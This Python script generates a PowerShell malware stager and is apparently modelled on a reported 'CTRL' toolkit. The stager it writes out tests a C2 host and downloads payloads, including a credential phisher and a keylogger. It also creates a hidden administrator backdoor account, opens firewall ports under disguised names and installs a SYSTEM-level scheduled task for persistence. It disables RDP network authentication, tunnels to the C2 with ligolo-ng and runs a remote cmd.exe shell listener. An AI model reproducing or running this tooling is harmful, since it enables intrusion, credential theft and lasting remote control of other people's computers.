#!/usr/bin/env python3
"""
CTRL PowerShell Stager Builder
===============================
Generates the in-memory PowerShell stager that:
1. Tests C2 connectivity
2. Downloads stage-2 payloads
3. Configures persistence
4. Creates backdoor users
5. Launches ligolo-ng agent
6. Spawns reverse shell

Based on Censys analysis of CTRL toolkit stager.
"""

import argparse
import textwrap

# ──────────────────────────────────────────────────────────────────
# Configuration
# ──────────────────────────────────────────────────────────────────

STAGER_CONFIG = {
    "c2_host": "hui228.ru",
    "c2_port": 7000,
    "payload_url": "http://hui228.ru:8080",
    "backdoor_user": "BackdoorAdmin",
    "backdoor_pass": "P@ssw0rd!2026#Secure",
    "shell_port": 5267,
    "install_dir": "C:\\Temp",
    "ligolo_agent": "ligolo_agent.exe",
}


def build_stager(c2_host: str, c2_port: int, payload_url: str) -> str:
    """
    Build the PowerShell stager script.
    
    This script runs entirely in memory and performs:
    1. Connectivity test to C2
    2. Payload downloads
    3. Persistence setup
    4. Backdoor user creation
    5. Firewall rule modifications
    6. ligolo-ng agent launch
    7. Reverse shell spawn
    """
    
    config = STAGER_CONFIG.copy()
    config.update({
        "c2_host": c2_host,
        "c2_port": c2_port,
        "payload_url": payload_url,
    })
    
    stager = f'''
# ═══════════════════════════════════════════════════════════════════
# CTRL PowerShell Stager — Stage 1
# ═══════════════════════════════════════════════════════════════════

$ErrorActionPreference = "SilentlyContinue"
$ProgressPreference = "SilentlyContinue"

# ───────────────────────────────────────────────────────────────────
# Configuration
# ───────────────────────────────────────────────────────────────────

$C2Host = "{config['c2_host']}"
$C2Port = {config['c2_port']}
$PayloadURL = "{config['payload_url']}"
$InstallDir = "{config['install_dir']}"
$BackdoorUser = "{config['backdoor_user']}"
$BackdoorPass = "{config['backdoor_pass']}"
$ShellPort = {config['shell_port']}

# ───────────────────────────────────────────────────────────────────
# Helper Functions
# ───────────────────────────────────────────────────────────────────

function Test-TCPConnection {{
    param([string]$Host, [int]$Port, [int]$Timeout = 3000)
    try {{
        $tcpClient = New-Object System.Net.Sockets.TcpClient
        $connect = $tcpClient.BeginConnect($Host, $Port, $null, $null)
        $wait = $connect.AsyncWaitHandle.WaitOne($Timeout, $false)
        if ($wait) {{
            $tcpClient.EndConnect($connect)
            $tcpClient.Close()
            return $true
        }}
        $tcpClient.Close()
        return $false
    }} catch {{
        return $false
    }}
}}

function Download-File {{
    param([string]$URL, [string]$OutFile)
    try {{
        $webClient = New-Object System.Net.WebClient
        $webClient.DownloadFile($URL, $OutFile)
        return (Test-Path $OutFile)
    }} catch {{
        return $false
    }}
}}

function Add-FirewallRule {{
    param([string]$RuleName, [int]$Port, [string]$Direction = "Inbound")
    try {{
        netsh advfirewall firewall delete rule name="$RuleName" | Out-Null
        netsh advfirewall firewall add rule name="$RuleName" dir=$Direction action=allow protocol=TCP localport=$Port | Out-Null
    }} catch {{}}
}}

# ───────────────────────────────────────────────────────────────────
# Step 1: Test C2 Connectivity
# ───────────────────────────────────────────────────────────────────

if (-not (Test-TCPConnection -Host $C2Host -Port $C2Port)) {{
    # C2 unreachable, exit silently
    exit
}}

# ───────────────────────────────────────────────────────────────────
# Step 2: Prepare Installation Directory
# ───────────────────────────────────────────────────────────────────

if (-not (Test-Path $InstallDir)) {{
    New-Item -ItemType Directory -Path $InstallDir -Force | Out-Null
}}

# ───────────────────────────────────────────────────────────────────
# Step 3: Download Payloads
# ───────────────────────────────────────────────────────────────────

$Payloads = @{{
    "ctrl.exe" = "$InstallDir\\ctrl.exe"
    "ligolo_agent.exe" = "$InstallDir\\ligolo_agent.exe"
    "credential_phish.exe" = "$InstallDir\\credential_phish.exe"
    "keylogger.dll" = "$InstallDir\\keylogger.dll"
    "rdp_enabler.exe" = "$InstallDir\\rdp_enabler.exe"
}}

foreach ($payload in $Payloads.Keys) {{
    $url = "$PayloadURL/$payload"
    $outfile = $Payloads[$payload]
    Download-File -URL $url -OutFile $outfile | Out-Null
}}

# ───────────────────────────────────────────────────────────────────
# Step 4: Create Backdoor Local User
# ───────────────────────────────────────────────────────────────────

try {{
    # Check if user already exists
    $userExists = Get-LocalUser -Name $BackdoorUser -ErrorAction SilentlyContinue
    
    if (-not $userExists) {{
        # Create user
        $Password = ConvertTo-SecureString $BackdoorPass -AsPlainText -Force
        New-LocalUser -Name $BackdoorUser -Password $Password -FullName "System Administrator" -Description "System Maintenance Account" | Out-Null
        
        # Add to Administrators group
        Add-LocalGroupMember -Group "Administrators" -Member $BackdoorUser | Out-Null
        
        # Hide from login screen (optional)
        $regPath = "HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\SpecialAccounts\\UserList"
        if (-not (Test-Path $regPath)) {{
            New-Item -Path $regPath -Force | Out-Null
        }}
        Set-ItemProperty -Path $regPath -Name $BackdoorUser -Value 0 -Type DWord | Out-Null
    }}
}} catch {{}}

# ───────────────────────────────────────────────────────────────────
# Step 5: Configure Firewall Rules
# ───────────────────────────────────────────────────────────────────

# Allow RDP
Add-FirewallRule -RuleName "Remote Desktop" -Port 3389 -Direction "Inbound"

# Allow reverse shell port
Add-FirewallRule -RuleName "System Diagnostics" -Port $ShellPort -Direction "Inbound"

# Allow ligolo-ng agent outbound
Add-FirewallRule -RuleName "System Updates" -Port $C2Port -Direction "Outbound"

# ───────────────────────────────────────────────────────────────────
# Step 6: Setup Persistence (Scheduled Task)
# ───────────────────────────────────────────────────────────────────

try {{
    $TaskName = "SystemMaintenanceTask"
    $TaskDescription = "Performs routine system maintenance and diagnostics"
    
    # Delete existing task if present
    Unregister-ScheduledTask -TaskName $TaskName -Confirm:$false -ErrorAction SilentlyContinue
    
    # Create action (launch ligolo agent + ctrl.exe)
    $Action = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-WindowStyle Hidden -NoProfile -ExecutionPolicy Bypass -Command \\"Start-Process '$InstallDir\\ligolo_agent.exe' -ArgumentList '-connect $C2Host`:$C2Port -ignore-cert' -WindowStyle Hidden; Start-Process '$InstallDir\\ctrl.exe' -ArgumentList 'server' -WindowStyle Hidden\\""
    
    # Trigger: At logon + every 30 minutes
    $TriggerLogon = New-ScheduledTaskTrigger -AtLogOn
    $TriggerRepeat = New-ScheduledTaskTrigger -Once -At (Get-Date) -RepetitionInterval (New-TimeSpan -Minutes 30) -RepetitionDuration (New-TimeSpan -Days 9999)
    
    # Settings
    $Settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -Hidden
    
    # Register task (run as SYSTEM)
    Register-ScheduledTask -TaskName $TaskName -Description $TaskDescription -Action $Action -Trigger $TriggerLogon,$TriggerRepeat -Settings $Settings -User "SYSTEM" -RunLevel Highest -Force | Out-Null
}} catch {{}}

# ───────────────────────────────────────────────────────────────────
# Step 7: Enable RDP (if not already enabled)
# ───────────────────────────────────────────────────────────────────

try {{
    # Enable RDP
    Set-ItemProperty -Path "HKLM:\\System\\CurrentControlSet\\Control\\Terminal Server" -Name "fDenyTSConnections" -Value 0 | Out-Null
    
    # Enable Network Level Authentication (but allow without if needed)
    Set-ItemProperty -Path "HKLM:\\System\\CurrentControlSet\\Control\\Terminal Server\\WinStations\\RDP-Tcp" -Name "UserAuthentication" -Value 0 | Out-Null
    
    # Launch RDP enabler (unlimited sessions)
    if (Test-Path "$InstallDir\\rdp_enabler.exe") {{
        Start-Process "$InstallDir\\rdp_enabler.exe" -WindowStyle Hidden
    }}
}} catch {{}}

# ───────────────────────────────────────────────────────────────────
# Step 8: Launch ligolo-ng Agent
# ───────────────────────────────────────────────────────────────────

if (Test-Path "$InstallDir\\ligolo_agent.exe") {{
    Start-Process "$InstallDir\\ligolo_agent.exe" -ArgumentList "-connect $C2Host`:$C2Port -ignore-cert" -WindowStyle Hidden
}}

# ───────────────────────────────────────────────────────────────────
# Step 9: Launch CTRL Management Platform (Server Mode)
# ───────────────────────────────────────────────────────────────────

if (Test-Path "$InstallDir\\ctrl.exe") {{
    Start-Process "$InstallDir\\ctrl.exe" -ArgumentList "server" -WindowStyle Hidden
}}

# ───────────────────────────────────────────────────────────────────
# Step 10: Spawn Reverse Shell (cmd.exe listener on ligolo tunnel)
# ───────────────────────────────────────────────────────────────────

# Create a simple TCP reverse shell that listens on port $ShellPort
$ListenerScript = @"
while (`$true) {{
    try {{
        `$listener = [System.Net.Sockets.TcpListener]::new([System.Net.IPAddress]::Any, $ShellPort)
        `$listener.Start()
        `$client = `$listener.AcceptTcpClient()
        `$stream = `$client.GetStream()
        `$writer = [System.IO.StreamWriter]::new(`$stream)
        `$reader = [System.IO.StreamReader]::new(`$stream)
        `$writer.AutoFlush = `$true
        
        # Spawn cmd.exe and pipe I/O
        `$process = [System.Diagnostics.Process]::new()
        `$process.StartInfo.FileName = "cmd.exe"
        `$process.StartInfo.UseShellExecute = `$false
        `$process.StartInfo.RedirectStandardInput = `$true
        `$process.StartInfo.RedirectStandardOutput = `$true
        `$process.StartInfo.RedirectStandardError = `$true
        `$process.Start()
        
        # Output thread
        `$outputAction = {{
            try {{
                while (-not `$process.HasExited) {{
                    `$line = `$process.StandardOutput.ReadLine()
                    if (`$line) {{ `$writer.WriteLine(`$line) }}
                }}
            }} catch {{}}
        }}
        `$outputJob = [System.Management.Automation.PowerShell]::Create().AddScript(`$outputAction)
        `$outputJob.BeginInvoke()
        
        # Input loop
        while (`$client.Connected) {{
            `$command = `$reader.ReadLine()
            if (`$command) {{
                `$process.StandardInput.WriteLine(`$command)
            }}
        }}
        
        `$process.Kill()
        `$client.Close()
        `$listener.Stop()
    }} catch {{
        Start-Sleep -Seconds 5
    }}
}}
"@

# Launch reverse shell in background
Start-Job -ScriptBlock ([scriptblock]::Create($ListenerScript)) | Out-Null

# ───────────────────────────────────────────────────────────────────
# Step 11: Install Keylogger (Background Service)
# ───────────────────────────────────────────────────────────────────

# The keylogger will be loaded by ctrl.exe when operator issues command
# For now, just ensure the DLL is present

# ───────────────────────────────────────────────────────────────────
# End of Stager
# ───────────────────────────────────────────────────────────────────
'''
    
    return textwrap.dedent(stager).strip()


# ──────────────────────────────────────────────────────────────────
# CLI
# ──────────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description="CTRL PowerShell Stager Builder",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    
    parser.add_argument('--c2', default=STAGER_CONFIG['c2_host'],
                        help=f"C2 hostname/IP (default: {STAGER_CONFIG['c2_host']})")
    parser.add_argument('--port', type=int, default=STAGER_CONFIG['c2_port'],
                        help=f"C2 port (default: {STAGER_CONFIG['c2_port']})")
    parser.add_argument('--payload-url', default=STAGER_CONFIG['payload_url'],
                        help=f"Payload URL (default: {STAGER_CONFIG['payload_url']})")
    parser.add_argument('-o', '--output', default='stager.ps1',
                        help="Output file (default: stager.ps1)")
    
    args = parser.parse_args()
    
    stager = build_stager(args.c2, args.port, args.payload_url)
    
    with open(args.output, 'w') as f:
        f.write(stager)
    
    print(f"[+] Stager generated: {args.output}")
    print(f"    Size: {len(stager)} bytes")
    print(f"    C2: {args.c2}:{args.port}")
    print(f"    Payloads: {args.payload_url}")
    print()
    print("Test with:")
    print(f"    powershell.exe -ExecutionPolicy Bypass -File {args.output}")


if __name__ == "__main__":
    main()
